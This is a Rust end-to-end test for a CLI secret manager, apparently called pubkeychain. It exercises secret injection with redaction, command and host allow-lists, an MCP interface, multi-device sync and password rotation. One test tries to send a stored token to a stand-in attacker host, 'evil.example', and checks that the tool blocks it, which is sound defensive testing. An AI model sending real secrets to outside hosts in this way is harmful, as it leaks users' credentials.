//! End-to-end: the `pkc` binary against an in-process Pubky testnet.
//!
//! Needs PostgreSQL for the testnet homeserver, e.g.
//!   docker run -d --name pkc-postgres -e POSTGRES_PASSWORD=postgres -p 127.0.0.1:55432:5432 postgres:18
//!   TEST_PUBKY_CONNECTION_STRING=postgres://postgres:postgres@localhost:55432/postgres cargo test --test e2e_testnet
//! The test is skipped when TEST_PUBKY_CONNECTION_STRING is unset.

use std::io::{BufRead, BufReader, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::time::Duration;

const PKC: &str = env!("CARGO_BIN_EXE_pkc");
const MASTER: &str = "e2e-master-password";

fn pkc(home: &Path, args: &[&str], stdin: Option<&str>) -> Output {
    let mut cmd = Command::new(PKC);
    cmd.args(args)
        .env("PKC_HOME", home)
        .env("PKC_SECRET_BACKEND", "file");
    cmd.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = cmd.spawn().expect("spawn pkc");
    if let Some(input) = stdin {
        child
            .stdin
            .take()
            .unwrap()
            .write_all(input.as_bytes())
            .unwrap();
    }
    drop(child.stdin.take());
    child.wait_with_output().expect("pkc output")
}

#[track_caller]
fn ok(home: &Path, args: &[&str], stdin: Option<&str>) -> String {
    let out = pkc(home, args, stdin);
    let stdout = String::from_utf8_lossy(&out.stdout).to_string();
    assert!(
        out.status.success(),
        "pkc {args:?} failed\nstdout: {stdout}\nstderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    stdout
}

fn lock_all(homes: &[&Path]) {
    for h in homes {
        let _ = pkc(h, &["lock"], None);
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn full_flow_on_testnet() {
    if std::env::var("TEST_PUBKY_CONNECTION_STRING").is_err() {
        eprintln!("skipping: TEST_PUBKY_CONNECTION_STRING is not set");
        return;
    }
    let _testnet = pubky_testnet::StaticTestnet::start()
        .await
        .expect("start testnet");
    let tmp = tempfile::tempdir().unwrap();
    let a: PathBuf = tmp.path().join("a");
    let b: PathBuf = tmp.path().join("b");
    let c: PathBuf = tmp.path().join("c");
    let (a2, b2, c2) = (a.clone(), b.clone(), c.clone());
    let outcome = tokio::spawn(async move { scenario(&a2, &b2, &c2).await }).await;
    lock_all(&[&a, &b, &c]);
    if let Err(e) = outcome {
        std::panic::resume_unwind(e.into_panic());
    }
}

async fn scenario(a: &Path, b: &Path, c: &Path) {
    // Device A: new identity, signup, first push.
    let out = ok(
        a,
        &["init", "--testnet", "--new-identity", "--password-stdin"],
        Some(&format!("{MASTER}\n")),
    );
    assert!(out.contains("pushed local changes"), "{out}");
    let pubky = out
        .lines()
        .find_map(|l| l.strip_prefix("pubky:  "))
        .unwrap()
        .trim()
        .to_string();
    ok(
        a,
        &["unlock", "--password-stdin", "--ttl", "10m"],
        Some(&format!("{MASTER}\n")),
    );
    ok(
        a,
        &[
            "add",
            "Dev/Service",
            "-u",
            "bot",
            "--url",
            "https://api.service.test",
            "--secret-field",
            "token=tok_e2e_SECRET_999",
        ],
        None,
    );
    ok(
        a,
        &[
            "add",
            "Locked/OnlyCurl",
            "--secret-field",
            "key=only-for-curl-1234",
            "--cmds",
            "curl",
        ],
        None,
    );

    // run: injected, redacted.
    let out = ok(
        a,
        &[
            "run",
            "-e",
            "T=Dev/Service#token",
            "--",
            "sh",
            "-c",
            "echo got:$T",
        ],
        None,
    );
    assert_eq!(out.trim(), "got:[pkc:redacted]");
    // placeholders in args and stdin injection
    let out = ok(
        a,
        &["run", "--stdin", "Dev/Service#token", "--", "wc", "-c"],
        None,
    );
    assert_eq!(out.trim(), "18");
    // policy: command allow-list
    let denied = pkc(
        a,
        &[
            "run",
            "-e",
            "K=Locked/OnlyCurl#key",
            "--",
            "sh",
            "-c",
            "echo $K",
        ],
        None,
    );
    assert!(!denied.status.success());
    assert!(String::from_utf8_lossy(&denied.stderr).contains("may only be passed to"));
    // policy: http host binding
    let denied = pkc(
        a,
        &[
            "http",
            "-H",
            "X: {{Dev/Service#token}}",
            "https://evil.example/",
        ],
        None,
    );
    assert!(String::from_utf8_lossy(&denied.stderr).contains("may only be sent to"));
    // reveal needs the master password
    assert!(!pkc(a, &["get", "Dev/Service#token"], None).status.success());
    let out = ok(
        a,
        &["get", "Dev/Service#token", "--reveal", "--password-stdin"],
        Some(&format!("{MASTER}\n")),
    );
    assert_eq!(out, "tok_e2e_SECRET_999");

    // MCP: list + run through JSON-RPC.
    let mut mcp = Command::new(PKC)
        .arg("mcp")
        .env("PKC_HOME", a)
        .env("PKC_SECRET_BACKEND", "file")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut min = mcp.stdin.take().unwrap();
    let mut mout = BufReader::new(mcp.stdout.take().unwrap());
    let mut rpc = |msg: serde_json::Value| -> serde_json::Value {
        writeln!(min, "{msg}").unwrap();
        let mut line = String::new();
        mout.read_line(&mut line).unwrap();
        serde_json::from_str(&line).unwrap()
    };
    let init = rpc(
        serde_json::json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"e2e","version":"0"}}}),
    );
    assert_eq!(init["result"]["serverInfo"]["name"], "pubkeychain");
    let tools = rpc(serde_json::json!({"jsonrpc":"2.0","id":2,"method":"tools/list"}));
    assert!(tools["result"]["tools"].as_array().unwrap().len() >= 5);
    let list = rpc(
        serde_json::json!({"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"pkc_list","arguments":{}}}),
    );
    let text = list["result"]["content"][0]["text"].as_str().unwrap();
    assert!(
        text.contains("Dev/Service") && !text.contains("tok_e2e_SECRET_999"),
        "{text}"
    );
    let run = rpc(
        serde_json::json!({"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"pkc_run","arguments":{"command":["sh","-c","echo mcp:$T"],"env":{"T":"Dev/Service#token"}}}}),
    );
    let text = run["result"]["content"][0]["text"].as_str().unwrap();
    assert!(
        text.contains("mcp:[pkc:redacted]") && !text.contains("tok_e2e_SECRET_999"),
        "{text}"
    );
    let created = rpc(
        serde_json::json!({"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"pkc_create","arguments":{"path":"Agent/NewSignup","username":"agent@example.com","url":"https://signup.test"}}}),
    );
    assert_eq!(created["result"]["isError"], false, "{created}");
    drop(min);
    let _ = mcp.wait();

    // Device B: restore from the recovery phrase; vault comes from the homeserver.
    let phrase = ok(
        a,
        &["identity", "phrase", "--password-stdin"],
        Some(&format!("{MASTER}\n")),
    );
    let out = ok(
        b,
        &["init", "--testnet", "--phrase-stdin", "--password-stdin"],
        Some(&format!("{MASTER}\n{}\n", phrase.trim())),
    );
    assert!(out.contains(&pubky), "{out}");
    assert!(out.contains("(homeserver)"), "{out}");
    ok(
        b,
        &["unlock", "--password-stdin", "--ttl", "10m"],
        Some(&format!("{MASTER}\n")),
    );
    let listing = ok(b, &["ls"], None);
    assert!(
        listing.contains("Dev/Service") && listing.contains("Agent/NewSignup"),
        "{listing}"
    );

    // Concurrent edits on A and B merge.
    ok(a, &["config", "set", "auto_sync", "false"], None);
    ok(b, &["config", "set", "auto_sync", "false"], None);
    lock_all(&[a, b]);
    ok(
        a,
        &["unlock", "--password-stdin"],
        Some(&format!("{MASTER}\n")),
    );
    ok(
        b,
        &["unlock", "--password-stdin"],
        Some(&format!("{MASTER}\n")),
    );
    ok(a, &["add", "Merge/FromA", "--generate"], None);
    ok(b, &["add", "Merge/FromB", "--generate"], None);
    ok(a, &["sync"], None);
    let merged = ok(b, &["sync"], None);
    assert!(merged.contains("merged"), "{merged}");
    ok(a, &["sync"], None);
    for h in [a, b] {
        let l = ok(h, &["ls", "Merge/"], None);
        assert!(
            l.contains("Merge/FromA") && l.contains("Merge/FromB"),
            "{l}"
        );
    }

    // Device C: Pubky Ring route. A test signer stands in for the Ring app.
    let mut login = Command::new(PKC)
        .args(["login", "--testnet", "--password-stdin"])
        .env("PKC_HOME", c)
        .env("PKC_SECRET_BACKEND", "file")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stderr = BufReader::new(login.stderr.take().unwrap());
    let mut url = String::new();
    for _ in 0..200 {
        let mut line = String::new();
        if stderr.read_line(&mut line).unwrap() == 0 {
            break;
        }
        if line.starts_with("pubkyauth://") {
            url = line.trim().to_string();
            break;
        }
    }
    assert!(!url.is_empty(), "login printed no auth URL");
    let kp = pubkeychain::identity::keypair_from_phrase(phrase.trim()).unwrap();
    let ring = pubky::Pubky::testnet().unwrap().signer(kp);
    ring.approve_auth(&url).await.expect("approve auth");
    login
        .stdin
        .take()
        .unwrap()
        .write_all(format!("{MASTER}\n").as_bytes())
        .unwrap();
    let out = tokio::task::spawn_blocking(move || login.wait_with_output())
        .await
        .unwrap()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "login failed: {stdout} {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(stdout.contains(&pubky), "{stdout}");
    let status = ok(c, &["status"], None);
    assert!(status.contains("Pubky Ring session"), "{status}");
    ok(
        c,
        &["unlock", "--password-stdin", "--ttl", "10m"],
        Some(&format!("{MASTER}\n")),
    );
    let l = ok(c, &["ls"], None);
    assert!(l.contains("Merge/FromB"), "{l}");
    ok(c, &["add", "Ring/Written", "--generate"], None);
    let s = ok(c, &["sync"], None);
    assert!(s.contains("up to date") || s.contains("pushed"), "{s}");
    std::thread::sleep(Duration::from_millis(200));
    let l = ok(a, &["sync"], None);
    assert!(l.contains("pulled") || l.contains("merged"), "{l}");
    assert!(ok(a, &["ls", "Ring/"], None).contains("Ring/Written"));

    // Cross-device `pkc passwd` recovery (H4): Device A rotates the master password and pushes;
    // Device B (whose local file still has the old password and no unsynced edits) locks and
    // unlocks directly with the new password by pulling the re-keyed vault from the homeserver.
    let new_master = "e2e-rotated-master-2";
    ok(
        a,
        &["passwd", "--password-stdin"],
        Some(&format!("{MASTER}\n{new_master}\n")),
    );
    ok(b, &["lock"], None);
    ok(
        b,
        &["unlock", "--password-stdin", "--ttl", "10m"],
        Some(&format!("{new_master}\n")),
    );
    assert!(ok(b, &["ls", "Ring/"], None).contains("Ring/Written"));
}
